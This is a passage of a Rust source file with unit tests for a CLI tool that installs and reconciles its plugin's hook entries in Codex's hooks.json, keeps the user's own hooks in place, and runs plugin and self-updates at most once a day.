        let (source, target) = (entry.path(), to.join(entry.file_name()));
        let kind = entry.file_type()?;
        if entry.file_name() == ".git" || entry.file_name() == MARKER {
            continue;
        } else if kind.is_dir() {
            copy_tree(&source, &target)?;
        } else if kind.is_symlink() {
            symlink(&std::fs::read_link(&source)?, &target)?;
        } else {
            std::fs::copy(&source, &target)?;
        }
    }
    Ok(())
}

#[cfg(unix)]
fn symlink(target: &Path, link: &Path) -> std::io::Result<()> {
    std::os::unix::fs::symlink(target, link)
}

#[cfg(not(unix))]
fn symlink(_target: &Path, _link: &Path) -> std::io::Result<()> {
    Err(std::io::Error::from(ErrorKind::Unsupported))
}

/// Whether the installed plugin declares hooks of its own, as Codex reads
/// them: the file its manifest's `hooks` names, hooks given there inline, or,
/// with no `hooks` at all, `hooks/hooks.json`. A manifest or hooks file that
/// can't be read counts as declaring them, so actual's entries never run
/// beside the plugin's.
fn declares_hooks(plugin: &Path) -> bool {
    let read = |path: PathBuf| -> Option<Value> {
        serde_json::from_str(&std::fs::read_to_string(path).ok()?).ok()
    };
    let Some(manifest) = read(plugin.join(".codex-plugin/plugin.json")) else {
        return true;
    };
    let declared = match manifest.get("hooks") {
        Some(Value::String(file)) => plugin.join(file),
        None => plugin.join("hooks/hooks.json"),
        // Hooks given inline, in whatever shape.
        Some(_) => return true,
    };
    if !declared.is_file() {
        return false;
    }
    read(declared)
        .and_then(|hooks| hooks.get("hooks")?.as_object().cloned())
        .is_none_or(|events| {
            events
                .values()
                .any(|groups| groups.as_array().is_none_or(|g| !g.is_empty()))
        })
}

/// The copy's hooks, with [`PLACEHOLDER`] replaced by `marker`, the absolute
/// path of `codex-plugin/current`. Every hook must run through it, which is
/// how actual finds its own entries again, and no command may still name the
/// placeholder's variable, which the shell would expand to nothing.
fn template(copy: &Path, marker: &str) -> Result<Map<String, Value>, String> {
    let path = copy.join(TEMPLATE);
    let text = std::fs::read_to_string(&path)
        .map_err(|e| format!("couldn't read {}: {e}", path.display()))?;
    let events = serde_json::from_str::<Value>(&text.replace(PLACEHOLDER, marker))
        .ok()
        .and_then(|value| value.get("hooks")?.as_object().cloned())
        .ok_or_else(|| format!("{} isn't a hooks file.", path.display()))?;
    let invalid = events.values().any(|groups| {
        groups.as_array().is_none_or(|groups| {
            !groups.iter().all(is_ours)
                || commands(groups).any(|command| {
                    !command.contains(marker) || command.contains("ACTUAL_CODEX_PLUGIN")
                })
        })
    });
    if invalid {
        return Err(format!(
            "{} has a hook that doesn't run through {marker}, so none was written.",
            path.display()
        ));
    }
    Ok(events)
}

/// Each hook command in `groups`.
fn commands(groups: &[Value]) -> impl Iterator<Item = &str> {
    groups
        .iter()
        .filter_map(|group| group.get("hooks")?.as_array())
        .flatten()
        .map(|hook| hook.get("command").and_then(Value::as_str).unwrap_or(""))
}

/// Whether a group is actual's: it has hooks, and each runs a script
/// through a `codex-plugin/current` directory.
fn is_ours(group: &Value) -> bool {
    let suffix = owned_suffix();
    let group = std::slice::from_ref(group);
    commands(group).next().is_some() && commands(group).all(|command| command.contains(&suffix))
}

/// Make actual's groups in `hooks.json` at `path` what `wanted` lists, and
/// write the file only when that changes it. Codex keys its trust in a hook
/// by its position, so the user's groups never move: actual's are replaced
/// where they are, extra ones go after the user's, and only removing one of
/// actual's moves the groups after it.
fn reconcile(path: &Path, wanted: &Map<String, Value>) -> Result<(), String> {
    let path = std::fs::canonicalize(path).unwrap_or_else(|_| path.to_path_buf());
    let mut root = match std::fs::read_to_string(&path) {
        Ok(text) => serde_json::from_str::<Value>(&text)
            .ok()
            .filter(Value::is_object)
            .ok_or_else(|| format!("{} isn't valid JSON, so it was left alone.", path.display()))?,
        Err(e) if e.kind() == ErrorKind::NotFound => Value::Object(Map::new()),
        Err(e) => return Err(format!("couldn't read {}: {e}", path.display())),
    };
    let before = root
        .get("hooks")
        .cloned()
        .unwrap_or_else(|| Value::Object(Map::new()));
    let mut events = before
        .as_object()
        .cloned()
        .ok_or_else(|| format!("{}'s hooks aren't an object.", path.display()))?;
    let names: Vec<String> = events
        .keys()
        .chain(wanted.keys().filter(|name| !events.contains_key(*name)))
        .cloned()
        .collect();
    for name in names {
        let groups = match events.get(&name) {
            None => Vec::new(),
            Some(Value::Array(groups)) => groups.clone(),
            Some(_) => return Err(format!("{}'s {name} isn't a list.", path.display())),
        };
        let mut want = wanted
            .get(&name)
            .and_then(Value::as_array)
            .cloned()
            .unwrap_or_default()
            .into_iter();
        let mut merged: Vec<Value> = groups
            .into_iter()
            .filter_map(|group| {
                if is_ours(&group) {
                    want.next()
                } else {
                    Some(group)
                }
            })
            .collect();
        merged.extend(want);
        if merged.is_empty() {
            events.remove(&name);
        } else {
            events.insert(name, Value::Array(merged));
        }
    }
    let events = Value::Object(events);
    if events == before {
        return Ok(());
    }
    root["hooks"] = events;
    write_json(&path, &root).map_err(|e| format!("couldn't write {}: {e}", path.display()))
}

/// Replace `path` with `value` in one rename, keeping the file's permissions.
fn write_json(path: &Path, value: &Value) -> std::io::Result<()> {
    let mut text = serde_json::to_string_pretty(value)?;
    text.push('\n');
    write_text(path, &text)
}

/// Replace `path` with `text` in one rename, keeping the file's permissions.
fn write_text(path: &Path, text: &str) -> std::io::Result<()> {
    let dir = path.parent().unwrap_or(Path::new("."));
    std::fs::create_dir_all(dir)?;
    let mut file = tempfile::NamedTempFile::new_in(dir)?;
    file.write_all(text.as_bytes())?;
    if let Ok(meta) = std::fs::metadata(path) {
        file.as_file().set_permissions(meta.permissions())?;
    }
    file.persist(path).map_err(|e| e.error)?;
    Ok(())
}

#[cfg(all(test, unix))]
mod tests {
    use super::*;
    use crate::testutil::{write_executable_script, EnvGuard, ENV_MUTEX};
    use serde_json::json;
    use tempfile::{tempdir, TempDir};

    #[test]
    fn a_free_lock_is_taken_at_once_and_says_nothing() {
        let dir = tempdir().unwrap();
        let mut err = Vec::new();
        let lock = wait_for_lock(dir.path(), Duration::from_secs(5), PROGRESS_EVERY, &mut err);
        assert!(lock.unwrap().is_some());
        assert!(err.is_empty());
    }

    #[test]
    fn a_wait_for_the_lock_gives_up_at_its_bound_and_says_what_holds_it() {
        let dir = tempdir().unwrap();
        let _held = try_lock(&dir.path().join(LOCK_FILENAME)).unwrap();
        let _doing = Doing::start(dir.path(), "running brew update to upgrade actual to 9.9.9");
        let mut err = Vec::new();

        let started = std::time::Instant::now();
        let e = wait_for_lock(
            dir.path(),
            Duration::from_millis(1500),
            Duration::from_millis(500),
            &mut err,
        )
        .unwrap_err();

        let waited = started.elapsed();
        assert!(waited >= Duration::from_millis(1500), "{waited:?}");
        assert!(waited < Duration::from_secs(10), "{waited:?}");
        assert_eq!(e.exit_code(), 1);
        assert_eq!(
            e.to_string(),
            "Gave up after waiting 1s for a background actual update, which is still running brew update to upgrade actual to 9.9.9."
        );
        let hint = e.hint().unwrap();
        assert!(hint.contains("--wait <SECONDS>"), "{hint}");
        assert!(hint.contains("ACTUAL_NO_UPDATE_CHECK=1"), "{hint}");
        let err = String::from_utf8(err).unwrap();
        let mut lines = err.lines();
        assert_eq!(
            lines.next(),
            Some("Waiting for a background actual update to finish: it is running brew update to upgrade actual to 9.9.9.")
        );
        let progress: Vec<&str> = lines.collect();
        assert!(progress.len() >= 2, "{err}");
        assert!(progress.iter().all(|line| line.starts_with("Still waiting after ")
            && line.ends_with(": the background update is running brew update to upgrade actual to 9.9.9.")), "{err}");
    }

    #[test]
    fn a_wait_ends_when_the_holder_finishes_and_its_status_goes_with_it() {
        let dir = tempdir().unwrap();
        let held = try_lock(&dir.path().join(LOCK_FILENAME)).unwrap();
        let doing = Doing::start(dir.path(), "declaring the Actual hooks in Codex");
        let holder = std::thread::spawn(move || {
            std::thread::sleep(Duration::from_millis(400));
            drop(doing);
            drop(held);
        });
        let mut err = Vec::new();

        let lock = wait_for_lock(
            dir.path(),
            Duration::from_secs(20),
            PROGRESS_EVERY,
            &mut err,
        );

        holder.join().unwrap();
        assert!(lock.unwrap().is_some());
        assert_eq!(
            String::from_utf8(err).unwrap(),
            "Waiting for a background actual update to finish: it is declaring the Actual hooks in Codex.\n"
        );
        assert!(!dir.path().join(STATUS_FILENAME).exists());
        // A holder that never said what it does is still named.
        assert_eq!(current_step(dir.path()), UNKNOWN_STEP);
    }

    /// A home directory with the config directory, `CODEX_HOME`, a bin
    /// directory for fake agents, and Codex's cache of plugin versions.
    /// `HOME` is restored before the lock is released, since a tuple drops
    /// its first element first.
    struct Machine {
        home: TempDir,
        _env: (EnvGuard, std::sync::MutexGuard<'static, ()>),
    }

    impl Machine {
        fn new() -> Self {
            let lock = ENV_MUTEX.lock().unwrap_or_else(|e| e.into_inner());
            let home = tempdir().unwrap();
            let guard = EnvGuard::set("HOME", home.path().to_str().unwrap());
            for dir in ["config", "codex", "bin"] {
                std::fs::create_dir_all(home.path().join(dir)).unwrap();
            }
            Machine {
                home,
                _env: (guard, lock),
            }
        }
        fn dir(&self) -> PathBuf {
            self.home.path().join("config")
        }
        fn codex(&self) -> PathBuf {
            self.home.path().join("codex")
        }
        fn bin(&self) -> PathBuf {
            self.home.path().join("bin")
        }
        fn marker(&self) -> String {
            self.dir()
                .join("codex-plugin/current")
                .display()
                .to_string()
        }
        fn hooks(&self) -> Value {
            serde_json::from_str(&std::fs::read_to_string(self.codex().join("hooks.json")).unwrap())
                .unwrap()
        }

        /// Put plugin `version` in Codex's cache: bundling hooks, or with the
        /// template, whose Stop hook times out after `timeout`.
        fn plugin(&self, version: &str, bundled: bool, timeout: u64) -> PathBuf {
            let dir = self.codex().join(CODEX_CACHE).join(version);
            std::fs::create_dir_all(dir.join(".codex-plugin")).unwrap();
            std::fs::create_dir_all(dir.join("hooks")).unwrap();
            std::fs::create_dir_all(dir.join(".git")).unwrap();
            std::fs::write(dir.join(".git/HEAD"), "ref").unwrap();
            let manifest = json!({"name": "actual-cli", "version": version, "hooks": "./hooks/codex-hooks.json"});
            std::fs::write(dir.join(".codex-plugin/plugin.json"), manifest.to_string()).unwrap();
            let bundled_hooks = if bundled {
                json!({"hooks": {"Stop": [{"hooks": [{"type": "command", "command": "x"}]}]}})
            } else {
                json!({"hooks": {}})
            };
            std::fs::write(
                dir.join("hooks/codex-hooks.json"),
                bundled_hooks.to_string(),
            )
            .unwrap();
            std::fs::write(dir.join("hooks/preflight.sh"), "#!/bin/sh\n").unwrap();
            std::os::unix::fs::symlink("preflight.sh", dir.join("hooks/start.sh")).unwrap();
            std::fs::write(dir.join(TEMPLATE), template_text(timeout)).unwrap();
            dir
        }
    }

    fn template_text(timeout: u64) -> String {
        json!({"hooks": {
            "SessionStart": [{"matcher": "startup", "hooks": [
                {"type": "command", "command": format!("ACTUAL_HOOK_HOST=codex \"{PLACEHOLDER}\"/hooks/preflight.sh"), "timeout": 30}]}],
            "Stop": [{"hooks": [
                {"type": "command", "command": format!("ACTUAL_HOOK_HOST=codex \"{PLACEHOLDER}\"/hooks/plan-gate.sh"), "timeout": timeout}]}]
        }})
        .to_string()
    }

    fn user_group(name: &str) -> Value {
        json!({"hooks": [{"type": "command", "command": format!("/usr/local/bin/{name}")}]})
    }

    fn ours(marker: &str, script: &str, timeout: u64) -> Value {
        json!({"hooks": [{"type": "command", "command": format!("ACTUAL_HOOK_HOST=codex \"{marker}\"/hooks/{script}"), "timeout": timeout}]})
    }

    /// Where no plugin release can be downloaded from: nothing listens on
    /// the discard port.
    const NO_RELEASES: &str = "http://127.0.0.1:9";

    fn set_up(m: &Machine, version: &str, old: Option<&str>) -> Result<Outcome, String> {
        codex_hooks(
            &m.dir(),
            &m.codex(),
            NO_RELEASES,
            version,
            old,
            SystemTime::now(),
        )
    }

    /// [`install_copy`] of the plugin at `from`, as for an unsigned version.
    fn copy_from(
        from: &Path,
        copies: &Path,
        version: &str,
        now: SystemTime,
    ) -> std::io::Result<PathBuf> {
        let fill = |staging: &Path| copy_tree(from, staging);
        install_copy(copies, version, ".codex-plugin/plugin.json", fill, now)
    }

    #[test]
    fn declares_the_template_once_and_leaves_an_unchanged_file_alone() {
        let m = Machine::new();
        m.plugin("1.15.0", false, 200);
        set_up(&m, "1.15.0", None).unwrap();

        let marker = m.marker();
        assert_eq!(
            m.hooks()["hooks"]["Stop"],
            json!([ours(&marker, "plan-gate.sh", 200)])
        );
        assert_eq!(
            m.hooks()["hooks"]["SessionStart"][0]["matcher"],
            json!("startup")
        );
        let copy = m.dir().join("codex-plugin/1.15.0");
        assert!(copy.join("hooks/preflight.sh").is_file());
        assert!(!copy.join(".git").exists());
        assert_eq!(
            std::fs::read_link(copy.join("hooks/start.sh")).unwrap(),
            Path::new("preflight.sh")
        );
        assert_eq!(
            std::fs::read_link(m.dir().join("codex-plugin/current")).unwrap(),
            Path::new("1.15.0")
        );

        // A second run writes nothing: the file is the same inode, untouched.
        use std::os::unix::fs::MetadataExt;
        let path = m.codex().join("hooks.json");
        let before = std::fs::metadata(&path).unwrap();
        set_up(&m, "1.15.0", None).unwrap();
        let after = std::fs::metadata(&path).unwrap();
        assert_eq!(
            (before.ino(), before.mtime_nsec()),
            (after.ino(), after.mtime_nsec())
        );
    }

    #[test]
    fn a_changed_hook_is_replaced_where_it_is_and_the_users_hooks_never_move() {
        let m = Machine::new();
        let marker = m.marker();
        let file = json!({"other": true, "hooks": {
            "Stop": [user_group("first"), ours(&marker, "plan-gate.sh", 200), user_group("guard")],
            "PreToolUse": [ours(&marker, "gone.sh", 3), user_group("mine")],
            // A group the user added one of their own hooks to is theirs.
            "PostToolUse": [{"hooks": [
                {"type": "command", "command": format!("\"{marker}\"/hooks/brief.sh")},
                {"type": "command", "command": "/usr/local/bin/mine"}]}]
        }});
        std::fs::write(m.codex().join("hooks.json"), file.to_string()).unwrap();
        m.plugin("1.15.0", false, 250);

        set_up(&m, "1.15.0", None).unwrap();

        let hooks = m.hooks();
        assert_eq!(hooks["other"], json!(true));
        assert_eq!(
            hooks["hooks"]["Stop"],
            json!([
                user_group("first"),
                ours(&marker, "plan-gate.sh", 250),
                user_group("guard")
            ])
        );
        // Removing one of actual's is the one change that moves a later group.
        assert_eq!(hooks["hooks"]["PreToolUse"], json!([user_group("mine")]));
        assert_eq!(hooks["hooks"]["PostToolUse"], file["hooks"]["PostToolUse"]);
        assert_eq!(hooks["hooks"]["SessionStart"].as_array().unwrap().len(), 1);
    }

    #[test]
    fn entries_from_another_config_directory_are_replaced_not_doubled() {
        let m = Machine::new();
        let elsewhere = m.home.path().join("old/codex-plugin/current");
        let file = json!({"hooks": {"Stop": [ours(&elsewhere.display().to_string(), "plan-gate.sh", 200)]}});
        std::fs::write(m.codex().join("hooks.json"), file.to_string()).unwrap();
        m.plugin("1.15.0", false, 200);
        set_up(&m, "1.15.0", None).unwrap();
        assert_eq!(
            m.hooks()["hooks"]["Stop"],
            json!([ours(&m.marker(), "plan-gate.sh", 200)])
        );
    }

    #[test]
    fn a_plugin_that_declares_its_own_hooks_gets_none_from_actual() {
        let m = Machine::new();
        let marker = m.marker();
        let file =
            json!({"hooks": {"Stop": [ours(&marker, "plan-gate.sh", 200), user_group("guard")]}});
        std::fs::write(m.codex().join("hooks.json"), file.to_string()).unwrap();
        let plugin = m.plugin("1.14.1", true, 200);
        set_up(&m, "1.14.1", None).unwrap();
        assert_eq!(m.hooks()["hooks"], json!({"Stop": [user_group("guard")]}));

        // An unreadable manifest counts as declaring them; a hooks file
        // that isn't there, or declares none, doesn't.
        assert!(declares_hooks(&m.home.path().join("nowhere")));
        std::fs::write(
            plugin.join("hooks/codex-hooks.json"),
            r#"{"hooks":{"Stop":[]}}"#,
        )
        .unwrap();
        assert!(!declares_hooks(&plugin));
        std::fs::remove_file(plugin.join("hooks/codex-hooks.json")).unwrap();
        assert!(!declares_hooks(&plugin));
        // With no `hooks` in the manifest, Codex reads hooks/hooks.json.
        let manifest = plugin.join(".codex-plugin/plugin.json");
        std::fs::write(&manifest, r#"{"name":"actual-cli","version":"1.14.1"}"#).unwrap();
        assert!(!declares_hooks(&plugin));
        std::fs::write(
            plugin.join("hooks/hooks.json"),
            r#"{"hooks":{"Stop":[{"hooks":[]}]}}"#,
        )
        .unwrap();
        assert!(declares_hooks(&plugin));
        std::fs::write(&manifest, r#"{"hooks":{"hooks":{}}}"#).unwrap();
        assert!(declares_hooks(&plugin), "inline hooks");
    }

    #[test]
    fn a_template_hook_that_would_not_run_through_current_writes_nothing() {
        let m = Machine::new();
        let plugin = m.plugin("1.15.0", false, 200);
        let marker = m.marker();
        let cases = [
            // The variable without its braces is left for the shell.
            r#"{"hooks":{"Stop":[{"hooks":[{"type":"command","command":"\"${ACTUAL_CODEX_PLUGIN}\"/hooks/a.sh $ACTUAL_CODEX_PLUGIN"}]}]}}"#,
            r#"{"hooks":{"Stop":[{"hooks":[{"type":"command","command":"/bin/wrapper"}]}]}}"#,
            r#"{"hooks":{"Stop":{}}}"#,
            r#"{"hooks":[]}"#,
        ];
        for case in cases {
            std::fs::write(plugin.join(TEMPLATE), case).unwrap();
            assert!(template(&plugin, &marker).is_err(), "{case}");
        }
        std::fs::remove_file(plugin.join(TEMPLATE)).unwrap();
        assert!(template(&plugin, &marker)
            .unwrap_err()
            .contains("couldn't read"));
        // A copy that is already there is reused, so the hooks it has decide.
        set_up(&m, "1.15.0", None).unwrap_err();
        assert!(!m.codex().join("hooks.json").exists());
    }

    #[test]
    fn hooks_json_that_isnt_codexs_shape_is_left_alone() {
        let m = Machine::new();
        let path = m.codex().join("hooks.json");
        let wanted = Map::new();
        for text in [
            "{not json",
            "[]",
            r#"{"hooks":[]}"#,
            r#"{"hooks":{"Stop":{}}}"#,
        ] {
            std::fs::write(&path, text).unwrap();
            assert!(reconcile(&path, &wanted).is_err(), "{text}");
            assert_eq!(std::fs::read_to_string(&path).unwrap(), text);
        }
        std::fs::remove_file(&path).unwrap();
        std::fs::create_dir(&path).unwrap();
        assert!(reconcile(&path, &wanted)
            .unwrap_err()
            .contains("couldn't read"));
    }

    #[test]
    fn a_symlinked_hooks_json_keeps_its_link_and_mode() {
        use std::os::unix::fs::PermissionsExt;
        let m = Machine::new();
        let target = m.home.path().join("dotfiles-hooks.json");
        std::fs::write(&target, "{}").unwrap();
        std::fs::set_permissions(&target, std::fs::Permissions::from_mode(0o644)).unwrap();
        std::os::unix::fs::symlink(&target, m.codex().join("hooks.json")).unwrap();
        m.plugin("1.15.0", false, 200);
        set_up(&m, "1.15.0", None).unwrap();
        assert!(std::fs::symlink_metadata(m.codex().join("hooks.json"))
            .unwrap()
            .file_type()
            .is_symlink());
        assert!(std::fs::read_to_string(&target)
            .unwrap()
            .contains("plan-gate.sh"));
        let mode = std::fs::metadata(&target).unwrap().permissions().mode();
        assert_eq!(mode & 0o777, 0o644);
    }

    #[test]
    fn an_upgrade_swaps_current_keeps_the_old_copy_a_day_and_bridges_codexs_old_directory() {
        let m = Machine::new();
        m.plugin("1.15.0", false, 200);
        set_up(&m, "1.15.0", None).unwrap();
        // Codex upgrades: the old version's directory is gone.
        m.plugin("1.16.0", false, 200);
        std::fs::remove_dir_all(m.codex().join(CODEX_CACHE).join("1.15.0")).unwrap();
        let copies = m.dir().join(COPIES);
        std::fs::create_dir(copies.join("1.9.0.tmp-1")).unwrap();
        let file = std::fs::File::open(copies.join("1.9.0.tmp-1")).unwrap();
        file.set_modified(SystemTime::now() - 2 * KEEP).unwrap();

        set_up(&m, "1.16.0", Some("1.15.0")).unwrap();

        assert_eq!(
            std::fs::read_link(copies.join(CURRENT)).unwrap(),
            Path::new("1.16.0")
        );
        assert!(copies.join("1.15.0").is_dir(), "kept for a day");
        assert!(
            !copies.join("1.9.0.tmp-1").exists(),
            "a stale leftover goes"
        );
        // Codex's old directory holds the new copy as a real directory, which
        // Codex's app server accepts as a plugin root where it refuses a
        // symlink, and it never counts as an installed version.
        let bridge = m.codex().join(CODEX_CACHE).join("1.15.0");
        assert!(!std::fs::symlink_metadata(&bridge)
            .unwrap()
            .file_type()
            .is_symlink());
        assert!(bridge.join("hooks/preflight.sh").is_file());
        assert_eq!(
            std::fs::read_to_string(bridge.join(".codex-plugin/plugin.json")).unwrap(),
            std::fs::read_to_string(copies.join("1.16.0/.codex-plugin/plugin.json")).unwrap()
        );
        // An old version Codex kept isn't touched.
        m.plugin("1.17.0", false, 200);
        set_up(&m, "1.17.0", Some("1.16.0")).unwrap();
        assert!(!m
            .codex()
            .join(CODEX_CACHE)
            .join("1.16.0")
            .join(BRIDGE_MARK)
            .exists());
        // Once Codex removes the plugin, the bridge left in its cache doesn't
        // count as installed, so the next run removes actual's entries.
        for v in ["1.16.0", "1.17.0"] {
            std::fs::remove_dir_all(m.codex().join(CODEX_CACHE).join(v)).unwrap();
        }
        assert_eq!(cached_codex_plugin(&m.codex()), Installed::No);
        // A version cached under the plugin's ids from before its 2.0.0
        // rename isn't this plugin's.
        std::fs::create_dir_all(
            m.codex()
                .join("plugins/cache/actual-cli-skills/actual-cli/1.17.0"),
        )
        .unwrap();
        assert_eq!(cached_codex_plugin(&m.codex()), Installed::No);

        // More than a day later, the retired copy goes.
        copy_from(
            &m.codex().join(CODEX_CACHE).join("1.16.0"),
            &copies,
            "1.16.0",
            SystemTime::now() + 2 * KEEP,
        )
        .unwrap();
        assert!(!copies.join("1.15.0").exists());
        assert!(copies.join("1.16.0").is_dir());
    }

    #[test]
    fn refuses_odd_versions_missing_plugins_and_shared_directories() {
        let m = Machine::new();
        assert!(set_up(&m, "../1", None).unwrap_err().contains("version"));
        assert!(set_up(&m, "1.0.0", Some("x"))
            .unwrap_err()
            .contains("version"));
        assert!(set_up(&m, "1.0.0", None)
            .unwrap_err()
            .contains("isn't there"));
        // A plugin directory without a manifest isn't copied over current.
        let broken = m.home.path().join("broken");
        std::fs::create_dir(&broken).unwrap();
        assert!(copy_from(&broken, &m.dir().join(COPIES), "2.0.0", SystemTime::now()).is_err());
        assert!(!m.dir().join(COPIES).join("2.0.0").exists());
        // Copies outside the home directory are never written into a hook.
        m.plugin("1.15.0", false, 200);
        let shared = tempdir().unwrap();
        let err = codex_hooks(
            shared.path(),
            &m.codex(),
            NO_RELEASES,
            "1.15.0",
            None,
            SystemTime::now(),
        )
        .unwrap_err();
        assert!(err.contains("home directory"), "{err}");
        assert!(!m.codex().join("hooks.json").exists());
    }

    /// A fake agent: `plugin list --json` answers from `<name>.list`; an
    /// update step logs itself, then installs `<name>.next`, and for Codex
    /// replaces the old cached version with the new one, as Codex does.
    fn agent(m: &Machine, name: &str, installed: &str, next: Option<&str>) {
        let bin = m.bin();
        std::fs::write(bin.join(format!("{name}.list")), installed).unwrap();
        if let Some(next) = next {
            std::fs::write(bin.join(format!("{name}.next")), next).unwrap();
        }
        let script = format!(
            r#"#!/bin/sh
[ "$1" = __ready ] && exit 0
d="{bin}"
case "$*" in
  "plugin list --json") /bin/cat "$d/{name}.list"; exit 0 ;;
  "plugin marketplace list --json") exit 0 ;;
esac
echo "$*" >> "$d/{name}.log"
[ -f "$d/fail" ] && exit 3
[ -f "$d/{name}.next" ] && /bin/mv "$d/{name}.next" "$d/{name}.list" && [ -f "$d/{name}.swap" ] && /bin/sh "$d/{name}.swap"
exit 0
"#,
            bin = bin.display()
        );
        write_executable_script(&bin.join(name), script.as_bytes());
        let _ = (0..250).any(|_| {
            std::thread::sleep(Duration::from_millis(20));
            std::process::Command::new(bin.join(name))
                .arg("__ready")
                .status()
                .is_ok()
        });
    }

    fn log(m: &Machine, name: &str) -> Vec<String> {
        std::fs::read_to_string(m.bin().join(format!("{name}.log")))
            .unwrap_or_default()
            .lines()
            .map(str::to_string)
            .collect()
    }

    fn codex_list(version: &str) -> String {
        format!(r#"{{"installed":[{{"pluginId":"actual@actual-ai","version":"{version}"}}]}}"#)
    }

    fn claude_list(version: &str) -> String {
        format!(r#"[{{"id":"actual@actual-ai","version":"{version}"}}]"#)
    }

    static UPGRADES: std::sync::atomic::AtomicUsize = std::sync::atomic::AtomicUsize::new(0);

    fn context(m: &Machine, latest: fn(&Context) -> Option<String>) -> Context {
        Context {
            dir: m.dir(),
            path: m.bin().into_os_string(),
            codex_home: Some(m.codex()),
            config: Some(Config::default()),
            in_ci: false,
            in_subprocess: false,
            root: false,
            now: Utc::now(),
            latest,
            releases: NO_RELEASES.to_string(),
            upgrade: |_| {
                UPGRADES.fetch_add(1, std::sync::atomic::Ordering::SeqCst);
                Err(ActualError::SelfUpdateFailed {
                    message: "brew upgrade failed".into(),
                    hint: Some("Try again later.".into()),
                })
            },
        }
    }

    fn run_once(context: &Context, agent: Option<PluginAgent>) -> String {
        let mut err = Vec::new();
        run(context, agent, &mut err);
        String::from_utf8(err).unwrap()
    }

    #[test]
    fn updates_each_plugin_once_a_day_and_moves_codex_to_actuals_hooks() {
        let m = Machine::new();
        m.plugin("1.14.1", true, 200);
        agent(
            &m,
            "claude",
            &claude_list("1.14.1"),
            Some(&claude_list("1.15.0")),
        );
        agent(
            &m,
            "codex",
            &codex_list("1.14.1"),
            Some(&codex_list("1.15.0")),
        );
        // Codex's upgrade replaces the cached version with one that has no
        // hooks of its own.
        m.plugin("1.15.0", false, 200);
        let cache = m.codex().join(CODEX_CACHE);
        std::fs::write(
            m.bin().join("codex.swap"),
            format!("/bin/rm -r {}/1.14.1\n", cache.display()),
        )
        .unwrap();
        let context = context(&m, |_| None);

        let err = run_once(&context, None);

        assert!(err.contains("Claude Code from 1.14.1 to 1.15.0"), "{err}");
        assert_eq!(log(&m, "claude").len(), 2);
        assert_eq!(log(&m, "codex"), ["plugin marketplace upgrade actual-ai"]);
        assert!(m.hooks()["hooks"]["Stop"][0]["hooks"][0]["command"]
            .as_str()
            .unwrap()
            .contains(&m.marker()));
        assert!(cache.join("1.14.1").join(BRIDGE_MARK).is_file());

        // The same day: no agent is asked anything, and the hooks stay as
        // they are.
        std::fs::write(m.bin().join("codex.list"), "list was read").unwrap();
        let err = run_once(&context, Some(PluginAgent::Codex));
        assert!(err.is_empty(), "{err}");
        assert_eq!(log(&m, "codex").len(), 1);
        assert_eq!(
            std::fs::read_to_string(m.bin().join("codex.list")).unwrap(),
            "list was read"
        );

        // Once Codex removes the plugin, the next run removes the hooks,
        // still without asking Codex.
        std::fs::remove_dir_all(cache.join("1.15.0")).unwrap();
        run_once(&context, Some(PluginAgent::Codex));
        assert_eq!(m.hooks()["hooks"], json!({}));
        assert_eq!(log(&m, "codex").len(), 1);
    }

    #[test]
    fn a_failed_step_is_reported_and_the_rest_still_runs() {
        let m = Machine::new();
        agent(&m, "claude", &claude_list("1.14.1"), None);
        agent(&m, "codex", r#"{"installed":[]}"#, None);
        std::fs::write(m.bin().join("fail"), "").unwrap();
        let marker = m.marker();
        let file =
            json!({"hooks": {"Stop": [ours(&marker, "plan-gate.sh", 200), user_group("guard")]}});
        std::fs::write(m.codex().join("hooks.json"), file.to_string()).unwrap();
        std::fs::create_dir_all(m.dir().join("codex-plugin/1.15.0")).unwrap();
        let before = UPGRADES.load(std::sync::atomic::Ordering::SeqCst);
        let context = context(&m, |_| Some("999.0.0".into()));

        let err = run_once(&context, None);

        assert!(
            err.contains("brew upgrade failed\nTry again later.\n"),
            "{err}"
        );
        assert!(err.contains("claude plugin marketplace update"), "{err}");
        // Codex no longer has the plugin: actual's hooks go, the copy stays.
        assert_eq!(m.hooks()["hooks"], json!({"Stop": [user_group("guard")]}));
        assert!(m.dir().join("codex-plugin/1.15.0").exists());

        // A new actual that failed tries again later, and the
        // plugin step follows an upgrade whatever its own stamp says.
        run_once(&context, Some(PluginAgent::Claude));
        let later = Context {
            now: context.now + chrono::Duration::hours(25),
            ..context
        };
        run_once(&later, Some(PluginAgent::Claude));
        assert_eq!(
            UPGRADES.load(std::sync::atomic::Ordering::SeqCst) - before,
            2
        );
        assert_eq!(log(&m, "claude").len(), 2);
        // A failure with no hint prints just its message.
        let mut err = Vec::new();
        let failure = ActualError::PluginUpdate {
            message: "no luck".into(),
            hint: None,
            code: 1,
        };
        assert!(!report(Err(failure), &mut err));
        assert_eq!(String::from_utf8(err).unwrap(), "no luck\n");
    }

    static TRIES: std::sync::atomic::AtomicUsize = std::sync::atomic::AtomicUsize::new(0);

    /// How many times `upgrade` ran in four session starts: now, 30 minutes
    /// later, 61 minutes later, and the next day.
    fn tries(upgrade: fn(&str) -> Result<(), ActualError>) -> Vec<usize> {
        let m = Machine::new();
        let start = Utc::now();
        [0, 30, 61, 24 * 60 + 70]
            .into_iter()
            .map(|minutes| {
                let before = TRIES.load(std::sync::atomic::Ordering::SeqCst);
                let session = Context {
                    now: start + chrono::Duration::minutes(minutes),
                    ..context(&m, |_| Some("999.0.0".into()))
                };
                run_once(&Context { upgrade, ..session }, Some(PluginAgent::Claude));
                TRIES.load(std::sync::atomic::Ordering::SeqCst) - before
            })
            .collect()
    }

    #[test]
    fn a_release_is_tried_once_a_day_an_hour_after_a_failure_and_again_after_a_refusal() {
        // Each `Machine` holds the environment lock, so no other test runs
        // an upgrade while `tries` counts.
        fn upgraded(latest: &str) -> Result<(), ActualError> {
            assert_eq!(latest, "999.0.0");
            TRIES.fetch_add(1, std::sync::atomic::Ordering::SeqCst);
            Ok(())
        }
        fn failed(_: &str) -> Result<(), ActualError> {
            TRIES.fetch_add(1, std::sync::atomic::Ordering::SeqCst);
            Err(ActualError::SelfUpdateToolFailed {
                message: "bun add -g failed".into(),
                code: 1,
            })
        }
        fn refused(_: &str) -> Result<(), ActualError> {
            TRIES.fetch_add(1, std::sync::atomic::Ordering::SeqCst);
            Err(ActualError::SelfUpdateRefused {
                message: "not that copy".into(),
                hint: "Upgrade it yourself.".into(),
            })
        }
        assert_eq!(tries(upgraded), [1, 0, 0, 1]);
        assert_eq!(tries(failed), [1, 0, 1, 1]);
        assert_eq!(tries(refused), [1, 1, 1, 1]);
    }

    #[test]
